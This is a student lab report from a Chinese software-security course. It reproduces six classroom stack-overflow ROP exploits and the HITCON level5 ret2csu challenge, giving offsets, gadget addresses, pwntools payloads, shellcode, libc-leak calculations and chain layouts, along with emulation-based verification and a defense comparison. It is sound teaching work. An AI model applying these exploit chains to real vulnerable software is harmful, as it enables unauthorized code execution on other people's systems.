# 实验 2A：基于栈溢出的 ROP 利用

**姓名：**【待填写】  
**学号：**【待填写】  
**课程：**《软件与系统安全》  
**实验题目：**课堂 ROP 案例复现与中级 ret2csu 拓展  
**Git 仓库：**【待填写 GitHub／Gitee／GitLab 完整链接】  
**文档状态：**以静态核验与 CPU 级动态模拟（Unicorn）为证据基础；方括号内容须在提交前替换

## 摘要

本实验围绕 Linux x86／x86-64 平台上的栈溢出与返回导向编程（Return-Oriented Programming，ROP）展开。实验首先复现 ret2text、ret2shellcode、ret2syscall、ret2libc1、ret2libc2、ret2libc3 六个课堂案例，再完成 CTF-wiki 中级 ROP 中 HITCON level5 的 ret2csu 利用。六个课堂案例覆盖了返回到程序已有代码、返回到注入 shellcode、通过 gadget 构造系统调用、调用程序 PLT 中的 libc 函数、利用多次返回写入字符串，以及泄漏 GOT 以定位 libc 等关键技术。拓展题进一步展示在 64 位环境下如何借助 __libc_csu_init 中的通用指令片段控制 rdi、rsi、rdx，并以三个阶段依次完成 libc 地址泄漏、数据写入和 execve 调用。

实验脚本统一使用 Python 3 与 pwntools。相较于直接照抄地址，本实验优先从 ELF 符号表、PLT／GOT 和 gadget 搜索结果推导利用所需信息，并加入 libc 基址页对齐检查、输入长度检查以及自动化测试标记。报告重点说明每条 ROP 链为何这样构造、不同方法的前提与限制，以及复现过程中容易出现的版本和同步问题。

**关键词：**栈溢出；ROP；ret2libc；ret2csu；GOT／PLT；ASLR；NX

# 1 实验任务与环境

## 1.1 实验任务

根据课程实验说明，A 作业要求复现课堂讲授的 4～5 种 ROP 利用，并从 CTF-wiki 中级或高级 ROP 中任选一题完成实验过程和 Writeup，正文不少于 4 页。本实验为减少“只完成部分课堂类型”的歧义，复现全部 6 个课堂案例，并额外选择中级 ret2csu 作为拓展题。

实验需要形成以下成果：

1. 六个课堂案例与一个拓展案例的可执行 EXP、原始源码和必要二进制材料；
2. 各题保护机制、漏洞原因、偏移计算、gadget 与地址来源、ROP 链布局及结果的分析；
3. 不同利用方法之间的比较、常见故障处理和可复用方法论；
4. 可复现的静态证据文件、CPU 级动态模拟日志与演示视频（真实内核复跑为可选项）；
5. 完整 Git 提交记录及课程规定格式的 ZIP 提交包。

## 1.2 实验环境

实验主机为 Apple Silicon macOS。该平台无法直接加载 i386／x86-64 的 Linux ELF，因此本实验把验证拆成静态与动态两层，并在同一条工具链上完成：

| 层次 | 工具 | 作用 |
|---|---|---|
| 静态层 | pwntools ELF／ROP、capstone、`gen_evidence.py` | 解析保护机制、PLT／GOT、符号、字符串与 gadget，输出到 `evidence/` |
| 动态层 | Unicorn + `emulate_all.py` | 映射 ELF 段并执行 ROP 链与 shellcode，用桩替代 libc 函数并检查寄存器与参数 |
| 可选复跑层 | x86_64 Linux + 32 位运行库 | 用 `run_all.sh` 在真实内核下做端到端验证 |

所有脚本使用 Python 3 与 pwntools，项目内 `.venv` 已安装 pwntools、Unicorn 与 capstone。macOS 不提供 i386 objdump，因此报告中的反汇编证据统一由 capstone 生成，避免依赖本机 binutils。

各题可进入对应目录后运行：

```bash
python3 exploit.py          # 交互式验证
python3 exploit.py TEST=1   # 自动发送 echo ROP_OK; exit 并检查输出
```

Mac 上执行 `bash run_emulation.sh` 可批量运行 7 题 CPU 模拟，日志写入 `results_mac/`；`bash gen_evidence.py` 重新生成全部静态证据。`setup_ubuntu.sh` 与 `run_all.sh` 供可选的 Linux 复跑使用。

## 1.3 验证方法与边界

动态证据来自 CPU 级模拟，而非真实内核执行，原因有三点：实验主机是 arm64 macOS，无法加载 i386 ELF；Rosetta 仅覆盖 x86-64，且不提供 Linux 系统调用语义；ret2shellcode 还依赖 32 位内核的 `READ_IMPLIES_EXEC` 行为，只有在内核层才能精确复现。

模拟器的做法是按页映射 ELF 的 `PT_LOAD` 段，从 `main` 开始执行，并对依赖的 libc 函数打桩：`gets` 把 payload 写入目标地址，`system` 检查参数是否指向 `/bin/sh`，`write` 返回指定长度，`int 0x80` 检查 eax／ebx／ecx／edx。校验的是控制流、栈布局与参数，而不是“弹出了一个 shell”。

因此本报告不作“已获得真实 shell”的陈述。7 题均通过动态控制流验证：ret2text 与 ret2libc 系列到达参数正确的 `system` 调用，ret2shellcode 与 ret2syscall 到达寄存器正确的 `int 0x80`，ret2csu 完成 write 泄漏、16 字节 bss 写入与 execve 三阶段调用。模拟过程还揭示并修正了 ret2libc3 直接返回 `main` 导致的二次栈对齐问题，最终按课件返回 `_start`，两阶段均使用 112 字节偏移。

## 1.4 二进制保护概览

静态检查结果如下。除 ret2shellcode 外，课堂例题均为 32 位、无 Canary、无 PIE；ret2csu 为 64 位、无 Canary、无 PIE。

| 题目 | 架构 | NX／可执行区域 | PIE | Canary | 利用突破口 |
|---|---|---|---|---|---|
| ret2text | i386 | NX 开启 | 关闭 | 无 | gets 栈溢出，已有 system("/bin/sh") 代码 |
| ret2shellcode | i386 | 数据段仅 R/W，但 `PT_GNU_STACK` 带 X | 关闭 | 无 | gets 栈溢出，buf2 可复制并执行 shellcode |
| ret2syscall | i386 | NX 开启 | 关闭 | 无 | 静态二进制中存在充足 gadget 和 int 0x80 |
| ret2libc1 | i386 | NX 开启 | 关闭 | 无 | system@plt 与 /bin/sh 均已存在 |
| ret2libc2 | i386 | NX 开启 | 关闭 | 无 | 先用 gets 写入 /bin/sh，再调用 system |
| ret2libc3 | i386 | NX 开启 | 关闭 | 无 | 泄漏 GOT、计算 libc 基址、二次溢出 |
| ret2csu | amd64 | NX 开启 | 关闭 | 无 | CSU 通用 gadget 控制三个参数寄存器 |

# 2 ROP 原理与通用分析方法

## 2.1 从栈溢出到控制流劫持

32 位课堂例题中的 `main` 均包含 100 字节栈缓冲区，并无长度限制地调用 `gets`。编译后的栈帧除缓冲区外还包含对齐空间与保存的 `ebp`。调试可确认缓冲区首地址到保存的 `ebp` 相距 `0x6c` 字节，因此到函数返回地址的总偏移为：

```text
offset = 0x6c + 4 = 112 字节
```

其中额外的 4 字节对应 i386 下保存的 `ebp`。输入前 112 字节用于覆盖局部变量、对齐空间和保存的 `ebp`，随后的 4 字节覆盖原返回地址。函数尾声执行 `ret` 时，该值被弹入 `eip`，程序由此进入攻击者指定的代码位置。

ret2csu 使用 64 位栈帧，漏洞函数的缓冲区为 128 字节，保存的 `rbp` 为 8 字节，因此返回地址偏移为 `0x80 + 8 = 136` 字节。偏移必须与具体二进制调试结果一致，不能仅由 C 语言数组大小推断。

## 2.2 ROP 的本质

NX 使栈等数据区域不可执行，但并不阻止程序返回至已有代码。ROP 将程序或共享库中以 `ret` 结尾的短指令序列称为 gadget，通过栈上连续布置“gadget 地址—参数—gadget 地址”的形式，使每次 `ret` 都进入下一片段。攻击者由此复用已有指令完成寄存器赋值、内存读写、函数调用或系统调用。

ROP 成立至少需要两个条件：一是漏洞能够控制返回地址和后续栈内容；二是能够确定所需 gadget 或代码在运行时的地址。无 PIE 时主程序地址固定；ASLR 使 libc 等共享库基址随机化，但库内相对偏移不变，因此可以先泄漏一个已解析函数地址，再减去其在对应 libc 中的符号偏移得到基址。

## 2.3 i386 与 amd64 调用约定

i386 cdecl 主要通过栈传参。通过 `ret` 进入函数时，栈顶应依次布置函数返回地址和第一个参数。例如 `system("/bin/sh")` 的布局为：

```text
system 地址 | system 返回后的地址 | /bin/sh 地址
```

amd64 System V ABI 的前三个整数或指针参数分别通过 `rdi`、`rsi`、`rdx` 传递。ret2csu 的难点不再只是布置函数参数栈，而是找到能控制这些寄存器的 gadget。

## 2.4 通用分析流程

本实验采用以下流程：

1. 用 `file` 与 `checksec` 确定架构、链接方式和保护；
2. 结合源码与反汇编定位漏洞，确认可控输入长度；
3. 通过栈帧分析或调试计算返回地址偏移；
4. 盘点已有代码、字符串、PLT／GOT、可写段和 gadget；
5. 依据调用约定绘制栈布局，再编写 payload；
6. 处理多阶段输入输出同步，并检查 libc 版本是否匹配；
7. 用 `echo ROP_OK` 等明确标记验证是否真正获得命令执行能力；
8. 保存日志、证据文件、版本信息和 Git 记录，使结果可重复。

# 3 课堂案例复现

## 3.1 ret2text：返回到程序已有代码

程序 `secure()` 在随机数判断成立后调用 `system("/bin/sh")`，而 `main()` 中的 `gets(buf)` 允许覆盖返回地址。若直接返回 `secure()` 入口，仍会执行 `scanf` 和随机数比较，因此应返回至已经绕过判断、开始准备 `"/bin/sh"` 参数的位置。

静态核验得到：

```text
secure 入口：0x080485fd
目标位置：  0x0804863a = secure + 0x3d
溢出偏移：  112
```

核心 payload 为：

```python
payload = flat(b"A" * 112, 0x0804863a)
```

该例说明 ret2text 的关键不是机械地返回某个函数入口，而是选择能够满足寄存器、栈和前置条件的基本块入口。

【图 3-1】`secure()` 的 checksec、反汇编与入口选择见 `ex2A_src/evidence/ret2text.txt`：`0x0804863a` 之后的第一条指令是 `mov dword ptr [esp], 0x8048763`，即把 `/bin/sh` 地址放进 cdecl 参数位置，随即 `call system@plt`。

## 3.2 ret2shellcode：复制并执行注入代码

程序没有可直接利用的 `system("/bin/sh")`，但 `strncpy(buf2, buf, 100)` 会把输入前 100 字节复制到全局 `buf2`（`0x0804a080`）。把 shellcode 放在输入开头、填充到 112 字节、再把返回地址覆盖为 `buf2`，即可在 `main` 返回后直接执行注入代码。

需要澄清一个常见误解：`buf2` 所在的 `PT_LOAD` 段在文件中只有 R/W 权限，并不含 X。它之所以能被当作代码执行，是因为该二进制声明了可执行栈——`PT_GNU_STACK` 的 flags 为 R/W/X。老版本的 32 位 Linux 内核据此为进程设置 `READ_IMPLIES_EXEC`，使所有可读页同时可执行，`buf2` 才获得了执行权。这一点可以用 `evidence/ret2shellcode.txt` 中 `PT_GNU_STACK flags=RWX` 与 `PT_LOAD flags=RW` 的对照直接确认。`exploit.py` 也相应地把断言从“buf2 在可执行段内”改为“PT_GNU_STACK 带 X 位”，这样地址或链接选项一旦变化就会立即报错。

```python
shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(112, b"A") + p32(0x0804a080)
```

脚本还检查 `len(shellcode) <= 100`，避免 shellcode 超出 `strncpy` 的复制范围。严格来说，该例的核心是代码注入与返回跳转，不是依靠大量 gadget 完成计算的典型 ROP；将它与后续案例比较，可以清楚看到 NX 防护为何促使攻击者从“注入新代码”转向“复用已有代码”。

该例依赖 32 位内核的历史行为，不应把旧环境中的成功直接推论到现代系统。现代内核已经收紧了 `READ_IMPLIES_EXEC` 的适用范围，并且通常遵循 W^X：内存页不应同时可写和可执行。因此在较新发行版上，这道题即使拿到正确地址也可能在 `buf2` 处触发 SIGSEGV，这属于环境差异而不是 payload 错误。

【图 3-2】`buf2` 地址、`PT_LOAD` 与 `PT_GNU_STACK` 权限对照见 `ex2A_src/evidence/ret2shellcode.txt`；shellcode 长度断言（`<= 100`）与副本上界对应。

## 3.3 ret2syscall：用 gadget 构造 execve

ret2syscall 没有可直接调用的 `system`，但静态链接二进制包含 `/bin/sh`、寄存器控制 gadget 和 `int 0x80`。i386 Linux 中，`execve("/bin/sh", NULL, NULL)` 要求：

| 寄存器 | 目标值 | 含义 |
|---|---|---|
| eax | 11（0xb） | execve 系统调用号 |
| ebx | `/bin/sh` 地址 | 第一个参数 |
| ecx | 0 | argv 为 NULL |
| edx | 0 | envp 为 NULL |

静态核验得到以下地址：

```text
pop eax ; ret                         0x080bb196
pop edx ; pop ecx ; pop ebx ; ret     0x0806eb90
int 0x80                              0x08049421
/bin/sh                               0x080be408
```

ROP 链依次为：

```text
112 字节填充
pop eax ; ret
0xb
pop edx ; pop ecx ; pop ebx ; ret
0
0
binsh
int 0x80
```

三段 gadget 的 `ret` 将控制流依次交给下一段。这里栈既保存控制流，也保存 `pop` 指令所需数据，因此参数顺序必须与 gadget 中 `pop` 顺序严格一致。

【图 3-3】三段 gadget 与 `/bin/sh` 的地址均由 `evidence/ret2syscall.txt` 从二进制中重新解析得到，而非手工抄写；`emulate_ret2syscall.py` 在 `int 0x80` 处打印的 eax=0xb、ebx=0x80be408、ecx=edx=0 见 `results_mac/ret2syscall.log`。

## 3.4 ret2libc1：直接构造 system 栈帧

程序虽然 `secure()` 中执行的是 `system("shell!?")`，但主程序仍导入 `system`，且 `.rodata` 中存在 `/bin/sh`。因此无需计算 libc 基址，直接使用：

```text
system@plt = 0x08048460
/bin/sh    = 0x08048720
```

payload 为：

```python
payload = flat(b"A" * 112, system_plt, 0xdeadbeef, binsh)
```

`0xdeadbeef` 占据 `system` 返回地址的位置。`system` 并不知道自己由 `call` 还是 `ret` 进入，只按 cdecl 约定读取栈，因此伪造返回地址和参数即可完成调用。正式脚本也可以将该位置换成有效 `exit` 地址，使 shell 退出后程序干净结束。

【图 3-4】`system@plt=0x08048460`、`/bin/sh=0x08048720` 见 `evidence/ret2libc1.txt`；模拟日志 `results_mac/ret2libc1.log` 记录了 `system@plt received /bin/sh at 0x8048720`。

## 3.5 ret2libc2：二次输入写入 /bin/sh

ret2libc2 保留 `system`，但删除了二进制中的 `/bin/sh`。可写全局数组 `buf2` 位于 `0x0804a080`，程序又导入 `gets`，于是可拆成两步：先 `gets(buf2)` 写入字符串，再 `system(buf2)`。

第一条链的关键布局为：

```text
gets@plt
pop ebx ; ret       # 作为 gets 的返回地址，并清理一个栈参数
buf2                # gets 参数，随后被 pop 到 ebx
system@plt
0xdeadbeef          # system 返回地址
buf2                # system 参数
```

静态核验地址为 `gets@plt = 0x08048460`、`system@plt = 0x08048490`、`pop ebx ; ret = 0x0804843d`。第一行 payload 发送后，脚本再发送 `/bin/sh\x00`，使第二次 `gets` 将其写入 `buf2`。

另一种更短的链可以把 `system` 直接作为 `gets` 的返回地址，并布置两个 `buf2` 参数。但使用 `pop ebx ; ret` 的版本更清楚地展示“函数返回后清理参数并继续 ROP”的通用思路，因此本实验将其作为主方案。

【图 3-5】`gets@plt`、`system@plt`、`pop ebx ; ret` 与 `buf2` 的地址见 `evidence/ret2libc2.txt`；模拟器按调用顺序记录两次 `gets` 的目标地址，并校验 `system` 收到的 `buf2` 内容为 `/bin/sh`，见 `results_mac/ret2libc2.log`。

## 3.6 ret2libc3：泄漏 GOT 并分两阶段利用

ret2libc3 同时缺少可用的 `system` 地址和 `/bin/sh` 字符串，但动态链接提供了 PLT／GOT。某个 libc 函数完成延迟绑定后，其 GOT 项保存运行时真实地址。第一阶段调用 `puts(__libc_start_main@got)` 输出该地址，然后按课件返回 `_start`，重新经过标准程序入口并再次触发溢出。

静态核验得到：

```text
puts@plt               = 0x08048460
__libc_start_main@got  = 0x0804a024
_start                 = 0x080484d0
```

第一阶段：

```text
112 字节填充 | puts@plt | _start | __libc_start_main@got
```

脚本精确读取 4 字节泄漏值，并按下式计算：

```text
libc_base = leaked___libc_start_main - libc.sym["__libc_start_main"]
system    = libc_base + libc.sym["system"]
binsh     = libc_base + offset_of("/bin/sh")
exit      = libc_base + libc.sym["exit"]
```

脚本要求 `libc_base` 按 `0x1000` 页对齐，以尽早发现 libc 文件不匹配或接收解析错误。第二阶段再次使用 **112 字节**填充：

```text
112 字节填充 | system | exit | binsh
```

动态模拟证明，若第一阶段直接返回 `main`，第二次进入时的栈对齐会改变，继续套用 112 字节将跳到 `0x41414141`。原仓库旧脚本采用 `main + 104` 的配套组合，本实验则按课件采用 `_start + 112`；两种写法的入口环境不同，不能混搭。旧脚本的 Python 2 字符串写法也已统一迁移至 Python 3。

本地复现优先加载题目目录随附的 `libc.so`（不存在时回退到系统的 `/lib/i386-linux-gnu/libc.so.6`），保证运行时地址和静态符号偏移来自同一 libc；脚本中的页对齐断言会最先暴露 libc 不匹配。若攻击远程目标，则必须获得目标 libc 或通过多个泄漏值识别版本，不能拿本机任意 libc 偏移直接套用。

【图 3-6】`puts@plt`、`__libc_start_main@got` 与 `_start` 见 `evidence/ret2libc3.txt`；模拟器还原两阶段 `_start` 重启，得到的泄漏值 0xf7518540、基址 0xf7500000 满足页对齐断言，见 `results_mac/ret2libc3.log`。

# 4 中级拓展：ret2csu（HITCON level5）

## 4.1 题目条件与漏洞

level5 是 64 位动态链接程序，开启 NX、关闭 PIE、无 Canary。`vulnerable_function()` 定义 128 字节缓冲区，却调用 `read(0, buf, 512)`，因此返回地址偏移为 136 字节。程序没有 `system` 和 `/bin/sh`，主要可用操作为 `write` 与 `read`。

本题使用与 CTF-wiki 地址一致的 **HITCON level5**。另一个同名 level5 的 `__libc_csu_init` 位于不同地址，不能混用 EXP。静态断言已核对本题的：

```text
__libc_csu_init = 0x4005c0
CSU 调用段       = 0x400600
CSU 弹栈段       = 0x40061a
```

## 4.2 两段通用 gadget

弹栈段执行：

```asm
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret
```

调用段执行：

```asm
mov rdx, r13
mov rsi, r14
mov edi, r15d
call qword ptr [r12 + rbx*8]
add rbx, 1
cmp rbx, rbp
jnz 调用段
```

因此可以建立映射：`r13 -> rdx`、`r14 -> rsi`、`r15d -> edi`。令 `rbx = 0`、`rbp = 1`，则间接调用一次后 `rbx + 1 == rbp`，循环退出。`r12` 必须指向存放目标函数地址的内存，所以这里传入 `write@got` 或 `read@got`，而不是直接把 PLT 地址当作指针解引用。

调用段之后的 `add rsp, 8` 和 6 个 `pop` 共消耗 `0x38` 字节，之后 `ret` 才读取下一阶段返回地址。通用 CSU payload 为：

| 栈内容 | 作用 |
|---|---|
| 136 字节填充 | 覆盖缓冲区与保存的 rbp |
| csu_pop | 进入六寄存器弹栈段 |
| rbx=0、rbp=1 | 控制间接寻址和循环次数 |
| r12、r13、r14、r15 | 分别控制调用指针、rdx、rsi、edi |
| csu_call | 执行参数搬移和间接调用 |
| 0x38 字节填充 | 被吸收栈与六次弹栈消耗 |
| main | 返回主函数以便下一阶段 |

## 4.3 三阶段利用

**阶段一：泄漏 write 地址。** 调用 `write(1, write@got, 8)`，对应参数为 `r15=1`、`r14=write@got`、`r13=8`。读取 8 字节后计算：

```text
libc_base = write_addr - libc.sym["write"]
execve    = libc_base + libc.sym["execve"]
```

**阶段二：写入 execve 地址和字符串。** 调用 `read(0, bss, 16)`，随后发送 `p64(execve_addr) + b"/bin/sh\x00"`。此时 `.bss` 起始处保存可调用的 execve 地址，`bss+8` 保存字符串。

**阶段三：执行 execve。** 将 `r12=bss`，使 `call qword ptr [r12]` 调用刚写入的 execve；将 `rdi=bss+8`，`rsi=0`，`rdx=0`，形成 `execve("/bin/sh", NULL, NULL)`。

三个阶段都返回 `main`，利用其 `Hello, World` 输出作为同步标志。关键是第二阶段：漏洞函数的 `read(0, buf, 512)` 可能一次吞掉紧随其后的 16 字节数据，因此每段 CSU payload 都被断言为严格小于 512 字节，保证内核把它交给且只交给一次 `read`；脚本在收到 `Hello, World` 之后才发送下一段 payload 与 `.bss` 数据，用确定性的输入输出顺序替代原先的 `time.sleep()` 等待。

与 ret2libc3 相比，本题同样需要泄漏和多阶段控制，但额外解决 64 位寄存器传参问题；与 ret2syscall 相比，它没有直接布置 `rax=59` 和 `syscall`，而是复用 libc 的 execve，体现不同 binary 条件下利用链设计的差异。

【图 4-1】`__libc_csu_init` 的完整反汇编（含 `csu_call=0x400600`、`csu_pop=0x40061a`）由 capstone 生成，见 `evidence/ret2csu.txt`；三阶段动态结果见 `results_mac/ret2csu.log`。

# 5 不同利用思路的比较

| 方法 | 所需条件 | 是否需 libc 泄漏 | 主要优点 | 主要限制 |
|---|---|---|---|---|
| ret2text | 程序已有合适代码块 | 否 | 链最短，便于理解控制流劫持 | 目标代码必须满足前置条件 |
| ret2shellcode | 内核把可读页映射为可执行（历史行为） | 否 | 可直接执行任意 shellcode | 依赖旧内核策略，与现代 W^X 不符 |
| ret2syscall | 足够 gadget、syscall 指令与字符串 | 否 | 不依赖动态 libc 版本 | 静态大 binary 更容易满足，普通程序未必有 gadget |
| ret2libc1 | system 与 /bin/sh 均可定位 | 否 | 能直接展示 libc 函数调用栈 | 条件过于理想 |
| ret2libc2 | 有输入函数、可写区和 system | 否 | 通过二次输入补齐缺失字符串 | 需要连续控制多个函数调用 |
| ret2libc3 | 可输出 GOT、可再次触发漏洞 | 是 | 能绕过 ASLR 并调用完整 libc | 强依赖 libc 匹配和接收解析 |
| ret2csu | 有兼容 CSU gadget、可多次触发漏洞 | 是 | 可控制 amd64 前三个参数 | 链较长，CSU 随编译器版本变化 |

从防御角度看，NX 只阻止直接执行注入数据，不能单独阻止代码复用；ASLR 增加地址预测难度，但信息泄漏可恢复基址；无 PIE 又使主程序 gadget、PLT／GOT 地址保持固定；无 Canary 则让连续栈覆盖更容易直达返回地址。这些机制需要组合部署，并配合安全输入函数、最小权限和编译器现代防护。

# 6 复现中的关键问题与处理

## 6.1 Python 2 与 Python 3 的差异

旧 EXP 中 `'A' * 112` 是文本字符串，而 Python 3 的 pwntools 需要 `bytes`。本实验统一改为 `b"A"`、`b"/bin/sh\x00"`，并用 `flat` 或 `p32／p64` 生成二进制地址。泄漏数据采用 `recvn(4)` 或 `recvn(8)` 精确读取，避免把后续提示文本混入地址。

## 6.2 libc 与动态加载器匹配

直接 `LD_PRELOAD` 一个不同版本的完整 libc 可能与系统 loader 冲突。本地实验采用“运行时使用哪个 libc，就分析哪个 libc”的方式。远程利用则必须取得目标 libc 或使用可靠的版本识别方法。`libc_base & 0xfff == 0` 只能作为合理性检查，不能替代版本匹配。

## 6.3 输入输出同步

`sendlineafter` 用于等待题目提示，避免在程序尚未进入读取函数时盲目发送。ret2libc3 第一阶段先读 4 字节地址，再等待第二次提示；ret2csu 用 `Hello, World` 区分三轮 `main`，并通过“payload 严格小于 512 字节 + 每轮等待 banner”保证两次输入不会被同一次 `read` 合并。

## 6.4 不盲抄同名题地址

静态核验曾发现另一个 level5 的 `__libc_csu_init` 与本题不同。最终脚本通过断言检查 `csu_call=0x400600`、`csu_pop=0x40061a`。这一事实说明 Writeup 应记录 binary 来源、Build ID 或 SHA-256，而不能只写题目名称。

## 6.5 自动验证而非“看似弹 shell”

每题支持 `TEST=1`：获得 shell 后自动发送 `echo ROP_OK; exit`，只有输出中出现明确标记才判定通过。这种方式比仅凭进程没有退出或出现交互提示更可靠，也便于批量复测和保存日志。

# 7 Best Practice 与方法论总结

1. **先固定证据，再构造利用。** 保存 binary、libc、源码、哈希和工具版本，确保写报告时仍能追溯每个地址的来源。
2. **把栈布局画出来。** 每个地址、参数和填充都应能对应到 `ret`、`pop` 或函数调用约定，不以“脚本能跑”代替解释。
3. **优先自动解析，关键处保留断言。** PLT／GOT、字符串和通用符号尽量从 ELF 获取；与具体题目绑定的 gadget 地址则用静态核验和断言固定。
4. **分阶段验证。** 先验证偏移和单个控制流，再验证泄漏，最后执行完整链。多阶段题目应在每个阶段打印可检查的信息。
5. **区分环境限制与利用错误。** RWX 段受内核影响、libc 偏移受版本影响、输入同步受 I/O 影响，不能把所有崩溃都归因于 payload 偏移。
6. **记录失败与修正。** 例如同名 level5 地址不一致、旧脚本 Python 2 字节类型、ret2libc3 二次入口栈对齐差异，都是理解利用条件的重要证据。
7. **用可重复结果收尾。** 保留 `run_emulation.sh`、`run_all.sh`、`gen_evidence.py`、逐题日志和 Git 提交记录；日志中同时体现题目名称、关键输出与 `ROP_OK` 判据。

# 8 实验结果与证据清单

## 8.1 已完成的静态检查

- 7 个目标均为预期 x86／x86-64 ELF，格式与架构由 ELF 头直接确认；
- 7 份 EXP 已通过 Python 3 语法编译检查；
- ret2text 目标 `0x0804863a`、ret2shellcode 的 `buf2=0x0804a080` 已核对；
- ret2syscall 四类关键地址与课件一致；
- ret2libc1／2／3 的 PLT／GOT 和主要符号已核对；
- HITCON level5 的 CSU 两段地址和指令已核对；
- 所有脚本均具备 `TEST=1` 自动运行检查接口。

为了让报告中的每个地址都能被复核，`gen_evidence.py` 直接从二进制重新解析保护机制、段权限、PLT／GOT、符号、字符串与 gadget，并用 capstone 生成反汇编，结果写入 `ex2A_src/evidence/`。同时，6 份课堂 EXP 与 ret2csu 脚本都在构造 payload 前加入了地址断言，把“报告里写的地址”和“二进制里实际的地址”绑定在一起：一旦换题、重编译或误用同名题目，脚本会立即失败，而不是产出一条看似成功的错误链。ret2csu 的 `csu_call=0x400600`、`csu_pop=0x40061a` 就是这样被锁定的。

## 8.2 Mac Unicorn 动态模拟结果

批量命令 `bash run_emulation.sh` 已完成 7 题复测，所有断言通过。日志位于 `ex2A_src/results_mac/`。复测脚本已改为“失败不中断、逐题留日志、最后汇总”，单题失败不会掩盖其余结果。

| 题目 | CPU 动态模拟结果 | 证据文件 |
|---|---|---|
| ret2text | 到达 system，参数为 /bin/sh | `results_mac/ret2text.log` |
| ret2shellcode | shellcode 到达 int 0x80，eax=11，ecx=edx=0 | `results_mac/ret2shellcode.log` |
| ret2syscall | 完整 ROP 链到达 int 0x80，四个寄存器及字符串正确 | `results_mac/ret2syscall.log` |
| ret2libc1 | system@plt 收到正确的 /bin/sh 地址 | `results_mac/ret2libc1.log` |
| ret2libc2 | 两次 gets 完成，system 收到含 /bin/sh 的 buf2 | `results_mac/ret2libc2.log` |
| ret2libc3 | _start 重启、两阶段 112 字节链、基址计算和干净退出通过 | `results_mac/ret2libc3.log` |
| ret2csu | write 泄漏、bss 写入、execve 三阶段全部通过 | `results_mac/ret2csu.log` |

这些日志是 CPU 指令级动态证据，不冒充 Linux 内核弹 shell 结果。

## 8.3 可选的真实内核复跑

在具备 32 位运行库的 x86_64 Linux 上，以下两条命令即可完成端到端验证，输出写入 `results_linux/`：

```bash
cd ex2A_src
bash setup_ubuntu.sh     # 安装 python3、binutils、gcc-multilib、libc6-i386 等
bash run_all.sh          # 逐题执行 exploit.py TEST=1，失败不中断并汇总
```

`run_all.sh` 以输出中是否出现 `ROP_OK` 判定成功，而不是仅看进程是否存活。若某题失败，日志中会保留完整的 pwntools 输出、接收到的原始字节和断言信息，便于区分“环境差异”（如 ret2shellcode 的内核策略、libc 版本不匹配）与“payload 错误”（如偏移或多阶段同步问题）。

## 8.4 证据文件清单

| 文件 | 内容 |
|---|---|
| `evidence/ret2text.txt` | checksec、段表、`secure()` 反汇编、入口地址 |
| `evidence/ret2shellcode.txt` | `buf2` 地址、`PT_LOAD` 与 `PT_GNU_STACK` 权限对照 |
| `evidence/ret2syscall.txt` | 三段 gadget、`int 0x80`、`/bin/sh` 地址 |
| `evidence/ret2libc1.txt` | `system@plt`、`/bin/sh` 字符串 |
| `evidence/ret2libc2.txt` | `gets@plt`、`system@plt`、`pop ebx ; ret`、`buf2` |
| `evidence/ret2libc3.txt` | `puts@plt`、`__libc_start_main@got`、`_start` |
| `evidence/ret2csu.txt` | CSU 完整反汇编、两段 gadget、bss 与 GOT 地址 |
| `results_mac/*.log` | 7 题 CPU 模拟结果 |

所有证据都能用 `python3 gen_evidence.py` 与 `bash run_emulation.sh` 原样重建，不依赖截图或手工记录。

# 9 提交前检查

1. 将封面姓名、学号和 Git 链接替换为真实信息；
2. 确保 GitHub／Gitee／GitLab 仓库保留完整提交记录，报告中写入可访问链接；
3. 提交前重跑 `bash run_emulation.sh` 与 `python3 gen_evidence.py`，确认日志和证据与报告一致；
4. 演示视频展示环境、关键分析、模拟验证的寄存器／参数输出以及 `ROP_OK` 判据，不只播放静态代码；
5. 按课程要求建立 `姓名_学号_EX2A` 文件夹，其中包含源码文件夹、MP4 和 PDF／DOCX 报告；
6. 仅使用 ZIP 且不加密，不提交 RAR、7z 或多余 README；
7. 最终检查报告正文不少于 4 页，并保留方法比较和 Best Practice 总结。

# 参考资料

[1] 刘鹏：《软件与系统安全》实验 2A & 2B 讲解，2026。  
[2] CTF-wiki：基本 ROP，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/ 。  
[3] CTF-wiki：中级 ROP——ret2csu，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/ 。  
[4] ctf-wiki/ctf-challenges：课堂例题及 HITCON level5 原始材料，https://github.com/ctf-wiki/ctf-challenges 。  
[5] pwntools 文档，https://docs.pwntools.com/ 。
